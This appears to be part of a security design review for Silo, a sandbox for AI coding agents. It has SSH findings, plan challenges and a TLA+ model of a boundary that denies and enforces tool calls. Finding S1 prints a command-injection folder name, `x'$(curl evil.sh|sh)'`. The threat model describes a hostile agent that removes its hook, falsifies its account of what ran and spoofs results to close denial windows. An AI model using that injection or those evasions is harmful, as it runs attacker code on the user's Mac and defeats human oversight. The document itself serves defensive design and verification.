  shell. Both strings come from the computer: the folder from where the program ran, the
  conversation id from its files. A folder named `x'$(curl evil.sh|sh)'` contains no `/`, so Linux
  allows it. In `ssh -t main 'cd <folder> && claude --resume <id>'`, it closes the quote and runs
  `curl` on the Mac. Quoting for two shells can be done right. The shape that needs none is
  `ssh -t main` with a fixed command of Silo's and the run's id: the Mac's command carries only
  Silo's own id, and the fixed command looks up the rest inside the computer.
- **S2.** For keyboard-interactive sign-in, OpenSSH shows the prompt the server writes. For a
  password, it asks `polarzero@main's password:`. An agent with sudo can make `sshd` refuse Silo's
  key and ask either way, with a prompt that names Silo. The three options in the table stop the
  client from asking.
- **S3.** The proxy check runs when `ssh` starts `silo proxy`. A later `ssh -O forward` goes
  through an existing shared connection, and `silo proxy` does not start again. Refusing any
  connection that would share itself closes this.
- **S4.** `-R 1080` with no target is a reverse dynamic forward. Every connection the computer
  sends to that port leaves from your Mac. `-D` is the other direction and opens nothing into the
  Mac.
- **S6.** `agents-making-computers` adds a way from inside a computer into the engine. Each item in
  the table is a line the answer could carry.

**Checklist for the Mac side.** Items 1 to 3 are from the 1 December report and kept for
completeness.

1. The entry: `ForwardAgent no`, `ForwardX11 no`, `ControlMaster no`, `ControlPath none`,
   `IdentitiesOnly yes`, `IdentityAgent none`, `StrictHostKeyChecking yes`, and a per-computer
   `UserKnownHostsFile` (1 December).
2. Add: `PreferredAuthentications publickey`, `PasswordAuthentication no`,
   `KbdInteractiveAuthentication no` (S2).
3. Check the include line at every start with `ssh -G` (1 December).
4. In `silo proxy`, read the parent's arguments and run `ssh -G` with them. Refuse when it prints
   `forwardagent yes`, `forwardx11 yes`, any `remoteforward` (dynamic included), a `tunnel` other
   than `no`, a `controlmaster` other than `no`, or a `controlpath` other than `none` (S3, S4).
5. In the same check, ask before sending any `sendenv` or `setenv` beyond `LANG` and `LC_*` (S5).
6. Write what the check allowed, and which program asked, as a fact (1 December).
7. Build no command on the Mac from a string chosen in the computer (S1).
8. When a fork becomes main, close any shared connection for the alias and rewrite its entry in
   one step (S7).
9. Where `ssh main.keep` is offered, say that the session is the agent's (S9).
10. Add a hostile `sshd` to the Mac kit that refuses the key and asks for a password, beside the
    tests the 1 December report proposes.

## Plan challenges

Each names an entry, a case and what I would put in its place.

1. **`denied-tool-call-mechanism`.** The answer says the window ends when "the agent program's next
   request carries a result for that call". In Google's format the result is matched by tool name
   (the entry's own note), so any request with an earlier result of that tool ends it (T1). A
   dropped reply leaves a window no result will end (T3), and a restart forgets every window (T2).
   Add: a window ends only on the request that continues the conversation at that reply, from the
   process that received it, or on a resend at the turn before; windows are written before the arm
   and synced to the probe at start; the probe holds a set of windows; every disarm is answered
   before anything is passed on (the note of 24 November found this live); every call of a reply is
   held until each is decided; a resend of a withheld request gets a final error; and the hold stays
   under the program's idle timeout.
2. **`denied-tool-call-mechanism`, "every new process and every file write that the agent program
   starts itself".** The seccomp probe of 24 November applies to every process the program started.
   `npm install`, started by an allowed call just before another call's denial, has its writes
   refused halfway (T4). Write: the program's own process and what it starts after the arm; a
   process already running, and what it starts, run on. Then add input to a running process (a
   shell session, `write_stdin`) to the calls the probe cannot make fail (T10), and say that an
   allowed call of the same program that starts in a window fails too (T11).
3. **`no-hook-for-a-denial`.** As in the advice above: a hook never decides or enforces; with your
   yes, a hook the vendor documents may give the model the precaution's reason; the probe enforces
   either way. The case is `EPERM … posix_spawn '/bin/bash'`, which tells the model nothing.
   It is polarzero's to rule, since it changes what the model reads.
4. **`tools-the-provider-runs`.** Add: a tool the provider ran is recorded as run there, with a
   denial as the precaution's opinion, never as denied. The case is a web fetch in an open computer,
   which ran before its block reached the boundary (T7).
5. **`code-mode-calls-reported`.** It reads Codex's report as "what Codex says ran". That report is
   written by the program a model drives. Add: it is compared with the processes and writes of the
   kernel ring, and a difference goes to `account-mismatch-precaution` (T8).
6. **`fork-and-sign-in`.** Two parts. "Made without the sign-ins" has to mean the bytes, not the
   file: zeroing the file still leaves earlier versions, and an earlier refresh token revokes main's
   login (L2). Say that every free block of the fork's copy is punched and copies are scrubbed by
   form. And "unless you, or a rule you set, let it carry one": for a login that rotates, the
   entry's own notes show a carried copy signs one computer out, and the model shows both (L5).
   Offer the carry only where the boundary holds the login, as for an API key or an MCP sign-in
   under `secret-placeholder`. Otherwise the fork signs in on its own.
7. **`what-a-restore-leaves`.** Add the login files of the programs Silo knows to what stays as it is
   now. The case is a checkpoint, a renewal, then a restore: main is signed out (L4).
8. **`forks-of-running-linux`.** A memory fork copies the tokens a program holds in memory, which no
   disk requirement reaches (L7). The entry should say what such a fork does with a login before it
   is built, or `fork-and-sign-in` holds only for forks that boot cold.
9. **`terminal-from-a-run`.** Add: the command on the Mac carries only Silo's own ids; the folder
   and the conversation are looked up inside the computer. The case is a folder name that runs
   `curl` on your Mac (S1).
10. **`computer-reached-over-ssh`.** The entry should refuse password and keyboard-interactive
    sign-in (S2). And the proxy check that the 1 December report proposes in place of
    `ClearAllForwardings` must also refuse shared connections and every remote forward, the
    dynamic kind included (S3, S4).
11. **`agents-making-computers`.** Count every computer an agent made, running or stopped, and its
    disk, against a limit. Say the in-computer `silo` command acts only on its own computer and the
    ones it made. Name the network mode in "never has more than". Add the command to `channel-list`
    as a way between computers. `mvp-api-v2` defines three surfaces, all on the Mac, so this needs a
    fourth, inside every computer, defined before it is built (S6).
12. **`fork-becomes-main`.** When the fork takes main's name, Silo's SSH entry for that name has to
    move to the fork's key and `known_hosts` in the same step, and any shared connection for the
    name be closed (S7).
13. **`each-call-on-its-own`**, low. Keep "not matched to the agent's next call". Add that a
    precaution may read the conversation so far, so a denied action split over two calls can be
    seen (T13).

## What was not verified

- No agent program, provider or `sshd` was run for this report. Program behaviour comes from the
  plan's notes: the 24 November spike, the Linux probe and the fake providers of `logins` and
  `fork-and-sign-in`.
- Whether Anthropic and OpenAI revoke a whole login when a replaced refresh token is used is
  modelled, as the notes of `logins` say it was before.
- That a program writes its login file by writing a new file and renaming it was not checked per
  program. A program that writes in place may reuse the same blocks.
- Punching free blocks in an APFS clone of an ext4 image was not measured on a Mac.
- The models are small: up to four conversations, one fault, one resend, three expiries (five in
  the wide login runs). A larger case may hold a failure these sizes miss.
- Each SSH finding is read from OpenSSH's documented behaviour and the 1 December report, not run.
- Codex's `write_stdin` and the idle timeouts of T14 are from knowledge of the programs, not read
  from their code for this report.

## The specs

Each config's first line says what it checks. Its second line lists the actions the gate requires
to fire. The run command, from a folder holding the spec and the config:

```
tools/tla/tlc -config HL_AEU.cfg SiloTrafficDenial.tla
```

The planted-fault configs `TM-never_release`, `LM_Sub` and `LM_Vault` were run with `-deadlock`
added.

### `SiloTrafficDenial.tla`

```tla
--------------------------- MODULE SiloTrafficDenial ---------------------------
(***************************************************************************)
(* A tool call denied in streamed model traffic, as `denied-tool-call` and *)
(* `denied-tool-call-mechanism` describe it: the boundary holds the block  *)
(* of a tool call while a precaution answers, arms the probe inside the    *)
(* computer, passes the reply on unchanged, and disarms the probe when the *)
(* agent program's next request carries the call's result.                *)
(*                                                                         *)
(* Actors: the provider, streaming one reply per conversation; the         *)
(* boundary; the probe, reached over one ordered stream each way (vsock);  *)
(* the agent program, whose model may be hostile, with a hostile process   *)
(* beside it. Faults: the boundary crashes; the program drops a reply that *)
(* is still coming (you interrupt it, or its idle timeout ends); a request *)
(* that is not the program's own turn; the hook removed; the program's own *)
(* account falsified.                                                      *)
(*                                                                         *)
(* Each conversation's reply, in the order the provider streams it:        *)
(*   A: a1 allowed, a2 denied; both run by the program                     *)
(*   B: b1 denied; B's provider keeps the reply (`previous_response_id`)   *)
(*   E: e1 allowed; E's program may falsify its own account                *)
(*   U: u0 allowed, u1 denied and a tool the probe cannot make fail        *)
(*      (a read, a running MCP server, input to a shell already running)   *)
(*   S: s1 denied, a tool the provider runs (web search, web fetch, MCP    *)
(*      connector): it ran before its block reached the boundary           *)
(* Each reply starts with text, so its first bytes reach the program       *)
(* before any tool call. A regenerated reply gets new call ids, written    *)
(* here as the attempt number. A reply's end arrives and is passed on with *)
(* its last call.                                                          *)
(***************************************************************************)
EXTENDS Naturals, FiniteSets, Sequences

CONSTANTS
  Convs,        \* the conversations in this run, a subset of {"A","B","E","U","S"}
  Eager,        \* the program starts a call when its block ends, before the reply ends
  Hook,         \* the program has a pre-tool hook that carries the boundary's answer
  Hostile,      \* hostile requests, a removed hook and a falsified own account can happen
  RestartReset, \* a boundary that keeps no windows clears the probe when it restarts
  MaxFaults,    \* boundary crashes plus dropped replies
  RetryCap,     \* times the program sends a cut request again before it gives up
  Rules,        \* the requirements in force
  Mutant        \* "none", or a deliberately broken boundary for the liveness checks

AllCalls == {"a1", "a2", "b1", "e1", "u0", "u1", "s1"}
ConvOf == [c \in AllCalls |-> CASE c \in {"a1", "a2"} -> "A"
                                [] c = "b1" -> "B"
                                [] c = "e1" -> "E"
                                [] c \in {"u0", "u1"} -> "U"
                                [] c = "s1" -> "S"]
Calls == {c \in AllCalls : ConvOf[c] \in Convs}
Pos == [c \in AllCalls |-> IF c \in {"a2", "u1"} THEN 2 ELSE 1]
Verdict == [c \in AllCalls |-> IF c \in {"a1", "e1", "u0"} THEN "allow" ELSE "deny"]
Kind == [c \in AllCalls |-> CASE c = "s1" -> "server"
                              [] c = "u1" -> "unfailable"
                              [] OTHER -> "local"]
ServerStateConvs == {"B"}
LiarConv == "E"

NoCall == "none"
R(x) == x \in Rules
CallsOf(k) == {c \in Calls : ConvOf[c] = k}
Before(c) == {d \in CallsOf(ConvOf[c]) : Pos[d] < Pos[c]}
Terminal == {"ran", "failed", "torn", "hookdenied"}
WithheldKind(c) == Verdict[c] = "deny" /\ Kind[c] = "unfailable"
CleanConvs == {k \in Convs : ~\E c \in CallsOf(k) : WithheldKind(c)}

(* The calls for which the boundary opens a window on the probe.           *)
Windowed(c) ==
  /\ Verdict[c] = "deny"
  /\ R("Unchanged")
  /\ \/ Kind[c] = "local"
     \/ Kind[c] = "server" /\ ~R("ServerTruth")

VARIABLES
  begun,     \* [Convs -> BOOLEAN] the reply's first bytes reached the program
  arr,       \* [Calls -> BOOLEAN] the call's block arrived whole at the boundary
  dec,       \* [Calls -> BOOLEAN] the precaution answered
  st,        \* [Calls -> {"held","fwd","stripped"}] what the boundary did with the block
  relJ,      \* [Calls -> BOOLEAN] a window was legitimately open while the call waited to run
  win,       \* windows the boundary holds open: <<call, attempt>>
  toProbe,   \* the ordered stream from the boundary to the probe
  fromProbe, \* the ordered stream of acknowledgements back
  acked,     \* arms the boundary saw acknowledged: <<call, attempt>>
  armed,     \* the probe's state; with ArmSet off, any element is one bit
  ex,        \* [Calls -> {"none","running","ran","failed","torn","hookdenied"}]
  saw,       \* [Calls -> {"none","error","reason","result","refusal"}] what the model reads
  turn,      \* [Convs -> {"active","sent","closing","done","errored"}]
  cut,       \* [Convs -> BOOLEAN] the program lost the reply and will send its request again
  lie,       \* [Convs -> Calls \cup {NoCall}] the call the program's own account misreports
  retries,   \* [Convs -> Nat] the attempt, which is also what the call ids are made from
  regen,     \* [Convs -> BOOLEAN] a request cut to withhold a call reached the provider again
  withheld,  \* [Convs -> BOOLEAN] the boundary cut this reply to withhold a call
  rec,       \* the record: a set of facts
  hookOK,    \* the hook is in place
  faults,
  unjust,    \* an allowed call failed though no window was open while it waited to run
  partial    \* a reply was cut to withhold a call after an allowed call of it was passed on

vars == << begun, arr, dec, st, relJ, win, toProbe, fromProbe, acked, armed, ex, saw,
           turn, cut, lie, retries, regen, withheld, rec, hookOK, faults, unjust, partial >>

Key(c) == << c, retries[ConvOf[c]] >>
NoKey == << NoCall, 0 >>
Msg(op, key, set) == [op |-> op, key |-> key, set |-> set]
KeysOf(k) == {p \in win : ConvOf[p[1]] = k}
AllArrived(k) == \A c \in CallsOf(k) : arr[c]
AllPassed(k) == \A c \in CallsOf(k) : st[c] # "held"

(* No disarm, sync or reset is waiting on either stream.                   *)
Quiet ==
  /\ \A i \in 1..Len(toProbe) : toProbe[i].op = "arm"
  /\ \A i \in 1..Len(fromProbe) : fromProbe[i].op = "arm"

(* A window is legitimately open from the denial until the request that    *)
(* ends it is forwarded.                                                   *)
Justified ==
  \E d \in Calls : Windowed(d) /\ dec[d] /\ turn[ConvOf[d]] \in {"active", "sent", "closing"}

Init ==
  /\ begun = [k \in Convs |-> FALSE]
  /\ arr = [c \in Calls |-> FALSE]
  /\ dec = [c \in Calls |-> FALSE]
  /\ st = [c \in Calls |-> "held"]
  /\ relJ = [c \in Calls |-> FALSE]
  /\ win = {}
  /\ toProbe = << >>
  /\ fromProbe = << >>
  /\ acked = {}
  /\ armed = {}
  /\ ex = [c \in Calls |-> "none"]
  /\ saw = [c \in Calls |-> "none"]
  /\ turn = [k \in Convs |-> "active"]
  /\ cut = [k \in Convs |-> FALSE]
  /\ lie = [k \in Convs |-> NoCall]
  /\ retries = [k \in Convs |-> 0]
  /\ regen = [k \in Convs |-> FALSE]
  /\ withheld = [k \in Convs |-> FALSE]
  /\ rec = {}
  /\ hookOK = Hook
  /\ faults = 0
  /\ unjust = FALSE
  /\ partial = FALSE

Live(k) == turn[k] = "active" /\ ~cut[k]

(* The provider starts the reply; its message start and text go through.   *)
StartReply(k) ==
  /\ Live(k) /\ ~begun[k]
  /\ begun' = [begun EXCEPT ![k] = TRUE]
  /\ UNCHANGED << arr, dec, st, relJ, win, toProbe, fromProbe, acked, armed, ex, saw,
                  turn, cut, lie, retries, regen, withheld, rec, hookOK, faults, unjust,
                  partial >>

(* A tool call's block arrives whole. A tool the provider runs has already *)
(* run: its result is in the same reply.                                   *)
ArriveCall(c) ==
  /\ Live(ConvOf[c]) /\ begun[ConvOf[c]] /\ ~arr[c]
  /\ \A d \in Before(c) : arr[d]
  /\ arr' = [arr EXCEPT ![c] = TRUE]
  /\ ex' = IF Kind[c] = "server" THEN [ex EXCEPT ![c] = "ran"] ELSE ex
  /\ UNCHANGED << begun, dec, st, relJ, win, toProbe, fromProbe, acked, armed, saw,
                  turn, cut, lie, retries, regen, withheld, rec, hookOK, faults, unjust,
                  partial >>

(* The precaution answers. A denial opens a window and asks the probe to   *)
(* arm. ServerTruth: a tool the provider ran is recorded as run there, and *)
(* the denial as an opinion about it.                                      *)
Decide(c) ==
  /\ Live(ConvOf[c]) /\ arr[c] /\ ~dec[c]
  /\ dec' = [dec EXCEPT ![c] = TRUE]
  /\ IF Windowed(c)
       THEN /\ win' = win \cup {Key(c)}
            /\ toProbe' = Append(toProbe, Msg("arm", Key(c), {}))
            /\ relJ' = [d \in Calls |-> relJ[d] \/ (st[d] = "fwd" /\ ex[d] = "none")]
       ELSE UNCHANGED << win, toProbe, relJ >>
  /\ rec' = rec \cup
       (IF Verdict[c] = "allow" THEN {}
        ELSE IF Kind[c] = "server" /\ R("ServerTruth")
               THEN {<< "ran_at_provider", c >>, << "opinion_deny", c >>}
               ELSE {<< "denied", c >>})
  /\ UNCHANGED << begun, arr, st, fromProbe, acked, armed, ex, saw, turn, cut,
                  lie, retries, regen, withheld, hookOK, faults, unjust, partial >>

ReleaseOK(c) ==
  LET k == ConvOf[c] IN
  /\ dec[c]
  /\ ~(WithheldKind(c) /\ R("Withhold"))
  /\ (Windowed(c) /\ R("ArmAck")) => Key(c) \in acked
  /\ R("DisarmAck") => Quiet
  /\ R("WholeReply") =>
       /\ AllArrived(k)
       /\ \A d \in CallsOf(k) :
            /\ dec[d]
            /\ (Windowed(d) /\ R("ArmAck")) => Key(d) \in acked
            /\ ~(WithheldKind(d) /\ R("Withhold"))
  /\ Mutant # "never_release"

(* The block goes to the program as it came. With Unchanged off, a denied  *)
(* call is replaced by a refusal (`denied-call-in-the-reply`).             *)
ReleaseCall(c) ==
  /\ Live(ConvOf[c]) /\ arr[c] /\ st[c] = "held"
  /\ \A d \in Before(c) : st[d] # "held"
  /\ ReleaseOK(c)
  /\ relJ' = [relJ EXCEPT ![c] = Justified]
  /\ IF Verdict[c] = "deny" /\ Kind[c] = "local" /\ ~R("Unchanged")
       THEN /\ st' = [st EXCEPT ![c] = "stripped"]
            /\ rec' = rec \cup {<< "changed", c >>}
       ELSE /\ st' = [st EXCEPT ![c] = "fwd"]
            /\ UNCHANGED rec
  /\ UNCHANGED << begun, arr, dec, win, toProbe, fromProbe, acked, armed, ex, saw, turn,
                  cut, lie, retries, regen, withheld, hookOK, faults, unjust, partial >>

(* A denied call the probe cannot make fail is not passed on. The reply    *)
(* has started, so the program gets an error inside the stream.            *)
CutReply(k) ==
  /\ R("Withhold") /\ Live(k) /\ ~AllPassed(k)
  /\ \E c \in CallsOf(k) : dec[c] /\ WithheldKind(c)
  /\ cut' = [cut EXCEPT ![k] = TRUE]
  /\ withheld' = [withheld EXCEPT ![k] = TRUE]
  /\ partial' = (partial \/ \E c \in CallsOf(k) : st[c] = "fwd" /\ Kind[c] = "local")
  /\ rec' = rec \cup {<< "withheld", k >>}
  /\ UNCHANGED << begun, arr, dec, st, relJ, win, toProbe, fromProbe, acked, armed, ex,
                  saw, turn, lie, retries, regen, hookOK, faults, unjust >>

(* The program runs a call it received. A hook in place asks the boundary  *)
(* first and refuses a denied call with the boundary's reason. Otherwise   *)
(* the armed probe makes the program's new processes and writes fail; a    *)
(* call it cannot make fail runs.                                          *)
Exec(c) ==
  LET k == ConvOf[c]
      out == IF Hook /\ hookOK /\ Verdict[c] = "deny" THEN "hookdenied"
             ELSE IF Kind[c] = "unfailable" THEN "ran"
             ELSE IF armed # {} THEN "failed"
             ELSE "running"
  IN
  /\ Live(k) /\ st[c] = "fwd" /\ ex[c] = "none" /\ Kind[c] # "server"
  /\ Eager \/ AllPassed(k)
  /\ ex' = [ex EXCEPT ![c] = out]
  /\ unjust' = (unjust \/ (out = "failed" /\ Verdict[c] = "allow" /\ ~Justified /\ ~relJ[c]))
  /\ UNCHANGED << begun, arr, dec, st, relJ, win, toProbe, fromProbe, acked, armed, saw,
                  turn, cut, lie, retries, regen, withheld, rec, hookOK, faults, partial >>

(* A call that started before the probe armed finishes. A probe over the   *)
(* program's whole process tree tears it. OwnProcessOnly: the probe refuses *)
(* only what the program's own process starts or writes, so a tool process *)
(* that started before the arm runs on.                                     *)
Finish(c) ==
  /\ ex[c] = "running"
  /\ ex' = [ex EXCEPT ![c] = IF armed # {} /\ ~R("OwnProcessOnly") THEN "torn" ELSE "ran"]
  /\ UNCHANGED << begun, arr, dec, st, relJ, win, toProbe, fromProbe, acked, armed, saw,
                  turn, cut, lie, retries, regen, withheld, rec, hookOK, faults, unjust,
                  partial >>

(* The program sends its next request, with one result for each call it   *)
(* received. A program driven to it may misreport one call in its account. *)
SendResults(k) ==
  /\ Live(k) /\ AllPassed(k)
  /\ \A c \in CallsOf(k) : Kind[c] = "server" \/ st[c] = "stripped" \/ ex[c] \in Terminal
  /\ turn' = [turn EXCEPT ![k] = "sent"]
  /\ saw' = [c \in Calls |->
               IF ConvOf[c] # k THEN saw[c]
               ELSE IF st[c] = "stripped" THEN "refusal"
               ELSE IF ex[c] = "hookdenied" THEN "reason"
               ELSE IF ex[c] \in {"failed", "torn"} THEN "error"
               ELSE "result"]
  /\ \E l \in (IF Hostile /\ k = LiarConv
                 THEN {c \in CallsOf(k) : ex[c] \in Terminal} \cup {NoCall}
                 ELSE {NoCall}) :
       lie' = [lie EXCEPT ![k] = l]
  /\ UNCHANGED << begun, arr, dec, st, relJ, win, toProbe, fromProbe, acked, armed, ex,
                  cut, retries, regen, withheld, rec, hookOK, faults, unjust, partial >>

(* The boundary reads the results. A result ends the window of the call    *)
(* with its id: the program writes none for a tool the provider ran. It    *)
(* checks the program's own account against what ran.                     *)
BGetResults(k) ==
  LET D == {p \in win : ConvOf[p[1]] = k /\ Kind[p[1]] # "server" /\ p[2] = retries[k]} IN
  /\ turn[k] = "sent"
  /\ win' = win \ D
  /\ toProbe' = IF D = {} THEN toProbe ELSE Append(toProbe, Msg("disarm", NoKey, D))
  /\ turn' = [turn EXCEPT ![k] = "closing"]
  /\ rec' = rec \cup
       (IF lie[k] = NoCall THEN {}
        ELSE IF R("CompareFacts") THEN {<< "mismatch", lie[k] >>}
        ELSE {<< "account", lie[k] >>})
  /\ UNCHANGED << begun, arr, dec, st, relJ, fromProbe, acked, armed, ex, saw, cut, lie,
                  retries, regen, withheld, hookOK, faults, unjust, partial >>

(* The boundary forwards the request. A provider that keeps the reply      *)
(* refuses a request without a result for each of its calls.               *)
BForward(k) ==
  LET reject == k \in ServerStateConvs /\ \E c \in CallsOf(k) : st[c] = "stripped" IN
  /\ turn[k] = "closing"
  /\ R("DisarmAck") => Quiet
  /\ turn' = [turn EXCEPT ![k] = IF reject \/ Mutant = "refuse_all" THEN "errored" ELSE "done"]
  /\ rec' = rec \cup (IF reject THEN {<< "rejected", k >>} ELSE {})
  /\ UNCHANGED << begun, arr, dec, st, relJ, win, toProbe, fromProbe, acked, armed, ex,
                  saw, cut, lie, retries, regen, withheld, hookOK, faults, unjust, partial >>

(* The program sends the same request again after it lost the reply.       *)
(* EndOnRetry: a request that continues the conversation at the turn       *)
(* before the reply ends every window of that reply. RefuseRetry: a request *)
(* cut to withhold a call gets a final error before any byte, unsent.      *)
Retry(k) ==
  LET D == IF R("EndOnRetry") THEN KeysOf(k) ELSE {} IN
  /\ turn[k] = "active" /\ cut[k]
  /\ win' = win \ D
  /\ toProbe' = IF D = {} THEN toProbe ELSE Append(toProbe, Msg("disarm", NoKey, D))
  /\ cut' = [cut EXCEPT ![k] = FALSE]
  /\ IF (withheld[k] /\ R("RefuseRetry")) \/ retries[k] >= RetryCap
       THEN /\ turn' = [turn EXCEPT ![k] = "errored"]
            /\ rec' = rec \cup (IF withheld[k] /\ R("RefuseRetry")
                                  THEN {<< "refused_retry", k >>} ELSE {})
            /\ UNCHANGED << begun, arr, dec, st, relJ, acked, ex, retries, regen >>
       ELSE /\ retries' = [retries EXCEPT ![k] = @ + 1]
            /\ regen' = [regen EXCEPT ![k] = @ \/ withheld[k]]
            /\ begun' = [begun EXCEPT ![k] = FALSE]
            /\ arr' = [c \in Calls |-> IF ConvOf[c] = k THEN FALSE ELSE arr[c]]
            /\ dec' = [c \in Calls |-> IF ConvOf[c] = k THEN FALSE ELSE dec[c]]
            /\ st' = [c \in Calls |-> IF ConvOf[c] = k THEN "held" ELSE st[c]]
            /\ relJ' = [c \in Calls |-> IF ConvOf[c] = k THEN FALSE ELSE relJ[c]]
            /\ acked' = {p \in acked : ConvOf[p[1]] # k}
            /\ ex' = [c \in Calls |-> IF ConvOf[c] = k THEN "none" ELSE ex[c]]
            /\ UNCHANGED << turn, rec >>
  /\ UNCHANGED << fromProbe, armed, saw, lie, withheld, hookOK, faults, unjust, partial >>

(* The probe applies the next message and acknowledges it. With ArmSet off *)
(* it holds one bit, which any disarm clears.                              *)
ProbeRecv ==
  /\ toProbe # << >>
  /\ LET m == Head(toProbe) IN
       /\ armed' = CASE m.op = "arm" -> armed \cup {m.key}
                     [] m.op = "disarm" -> IF Mutant = "never_disarm" THEN armed
                                           ELSE IF R("ArmSet") THEN armed \ m.set ELSE {}
                     [] m.op = "sync" -> m.set
                     [] m.op = "reset" -> {}
       /\ toProbe' = Tail(toProbe)
       /\ fromProbe' = Append(fromProbe, m)
  /\ UNCHANGED << begun, arr, dec, st, relJ, win, acked, ex, saw, turn, cut, lie,
                  retries, regen, withheld, rec, hookOK, faults, unjust, partial >>

BRecvAck ==
  /\ fromProbe # << >>
  /\ LET m == Head(fromProbe) IN
       /\ acked' = CASE m.op = "arm" -> acked \cup {m.key}
                     [] m.op = "sync" -> acked \cup m.set
                     [] OTHER -> acked
       /\ fromProbe' = Tail(fromProbe)
  /\ UNCHANGED << begun, arr, dec, st, relJ, win, toProbe, armed, ex, saw, turn, cut,
                  lie, retries, regen, withheld, rec, hookOK, faults, unjust, partial >>

(* Fault: the boundary crashes and restarts. Replies not wholly passed on  *)
(* are cut, and the program sends them again. Both probe streams reset.    *)
(* DurableWin: the windows are written before the arm and synced to the    *)
(* probe when the boundary starts.                                         *)
Crash ==
  /\ faults < MaxFaults
  /\ \A c \in Calls : ex[c] # "running"
  /\ faults' = faults + 1
  /\ cut' = [k \in Convs |-> cut[k] \/ (Live(k) /\ begun[k] /\ ~AllPassed(k))]
  /\ win' = IF R("DurableWin") THEN win ELSE {}
  /\ toProbe' = IF R("DurableWin") THEN << Msg("sync", NoKey, win) >>
                ELSE IF RestartReset THEN << Msg("reset", NoKey, {}) >>
                ELSE << >>
  /\ fromProbe' = << >>
  /\ acked' = {}
  /\ rec' = rec \cup {<< "boundary_restart", "x" >>}
  /\ UNCHANGED << begun, arr, dec, st, relJ, armed, ex, saw, turn, lie, retries, regen,
                  withheld, hookOK, unjust, partial >>

(* Fault: the program drops a reply that is still coming: you interrupt   *)
(* it, or its idle timeout ends while the boundary holds a call.           *)
Abandon(k) ==
  /\ faults < MaxFaults
  /\ Live(k) /\ begun[k] /\ ~AllPassed(k)
  /\ \A c \in CallsOf(k) : ex[c] # "running"
  /\ faults' = faults + 1
  /\ cut' = [cut EXCEPT ![k] = TRUE]
  /\ rec' = rec \cup {<< "abandoned", k >>}
  /\ UNCHANGED << begun, arr, dec, st, relJ, win, toProbe, fromProbe, acked, armed, ex,
                  saw, turn, lie, retries, regen, withheld, hookOK, unjust, partial >>

(* Hostile: a request that is not the program's turn carries what reads as *)
(* the call's result: one sent by a process beside the program, or a side  *)
(* request carrying history when results are matched by tool name.        *)
(* Anchored: only the request that continues the conversation at that      *)
(* reply, on a connection of the process that received it, ends a window.  *)
SideRequest(c) ==
  LET P == {p \in win : p[1] = c} IN
  /\ Hostile /\ P # {} /\ turn[ConvOf[c]] = "active"
  /\ rec' = rec \cup {<< "side_request", "x" >>}
  /\ IF R("Anchored")
       THEN UNCHANGED << win, toProbe >>
       ELSE /\ win' = win \ P
            /\ toProbe' = Append(toProbe, Msg("disarm", NoKey, P))
  /\ UNCHANGED << begun, arr, dec, st, relJ, fromProbe, acked, armed, ex, saw, turn,
                  cut, lie, retries, regen, withheld, hookOK, faults, unjust, partial >>

(* Hostile: the agent removes or changes the hook. The probe still holds.  *)
HookRemoved ==
  /\ Hostile /\ hookOK
  /\ hookOK' = FALSE
  /\ rec' = rec \cup {<< "hook_changed", "x" >>}
  /\ UNCHANGED << begun, arr, dec, st, relJ, win, toProbe, fromProbe, acked, armed, ex,
                  saw, turn, cut, lie, retries, regen, withheld, faults, unjust, partial >>

Terminating ==
  /\ \A k \in Convs : turn[k] \in {"done", "errored"}
  /\ toProbe = << >> /\ fromProbe = << >>
  /\ UNCHANGED vars

Next ==
  \/ \E k \in Convs : StartReply(k) \/ CutReply(k) \/ SendResults(k) \/ BGetResults(k)
                      \/ BForward(k) \/ Retry(k) \/ Abandon(k)
  \/ \E c \in Calls : ArriveCall(c) \/ Decide(c) \/ ReleaseCall(c) \/ Exec(c)
                      \/ Finish(c) \/ SideRequest(c)
  \/ ProbeRecv \/ BRecvAck \/ Crash \/ HookRemoved \/ Terminating

Fair ==
  /\ \A k \in Convs : /\ WF_vars(StartReply(k)) /\ WF_vars(CutReply(k))
                      /\ WF_vars(SendResults(k)) /\ WF_vars(BGetResults(k))
                      /\ WF_vars(BForward(k)) /\ WF_vars(Retry(k))
  /\ \A c \in Calls : /\ WF_vars(ArriveCall(c)) /\ WF_vars(Decide(c))
                      /\ WF_vars(ReleaseCall(c)) /\ WF_vars(Exec(c))
                      /\ WF_vars(Finish(c))
  /\ WF_vars(ProbeRecv) /\ WF_vars(BRecvAck)

Spec == Init /\ [][Next]_vars /\ Fair

-----------------------------------------------------------------------------
(* Safety *)

TypeOK ==
  /\ st \in [Calls -> {"held", "fwd", "stripped"}]
  /\ ex \in [Calls -> {"none", "running", "ran", "failed", "torn", "hookdenied"}]
  /\ saw \in [Calls -> {"none", "error", "reason", "result", "refusal"}]
  /\ turn \in [Convs -> {"active", "sent", "closing", "done", "errored"}]
  /\ faults \in 0..MaxFaults
  /\ \A k \in Convs : retries[k] \in 0..RetryCap

(* What a denial promises: the program never runs a call it was denied.    *)
DeniedNeverRuns ==
  \A c \in Calls : (Verdict[c] = "deny" /\ Kind[c] # "server") =>
                     ex[c] \notin {"running", "ran", "torn"}

(* An allowed call runs whole or fails before it starts.                   *)
NoTorn == \A c \in Calls : ex[c] # "torn"

(* The record never says a call was denied when it ran.                    *)
NoFalseDenial == \A c \in Calls : << "denied", c >> \in rec => ex[c] \notin {"running", "ran", "torn"}

(* An allowed call fails only when a denied call's window was open while   *)
(* it waited to run: the probe's lag after a window ends is that window's. *)
NoUnjustFailure == ~unjust

(* `denied-tool-call`: the model sees its own call, with an error.         *)
SeenAsOwnCallWithError ==
  \A c \in Calls : (Verdict[c] = "deny" /\ Kind[c] = "local") => saw[c] \in {"none", "error", "reason"}

(* The provider accepts every next request.                                *)
NextTurnAccepted == \A k \in Convs : << "rejected", k >> \notin rec

(* A reply cut to withhold a call is not generated, and paid for, again.   *)
NoRegenAfterWithhold == \A k \in Convs : ~regen[k]

(* `account-mismatch-precaution`: a falsified own account is a mismatch.   *)
LieFlagged ==
  \A k \in Convs : (lie[k] # NoCall /\ turn[k] \in {"closing", "done", "errored"}) =>
                     << "mismatch", lie[k] >> \in rec

(* A reply cut to withhold a call passed none of its calls on: an eager    *)
(* program would have run them, and runs them again on the retry.          *)
NoPartialWithhold == ~partial

(* `no-silent-change-to-traffic`.                                          *)
NoSilentChange == \A c \in Calls : st[c] = "stripped" => << "changed", c >> \in rec

(* Liveness *)

TurnsEnd == \A k \in Convs : <>(turn[k] \in {"done", "errored"})
CleanTurnsDone == \A k \in CleanConvs : <>(turn[k] = "done")
ProbeEndsDisarmed == <>[](armed = {})

(* Witnesses: each is checked as an invariant and must be violated, which  *)
(* shows that the state it negates is reachable.                           *)
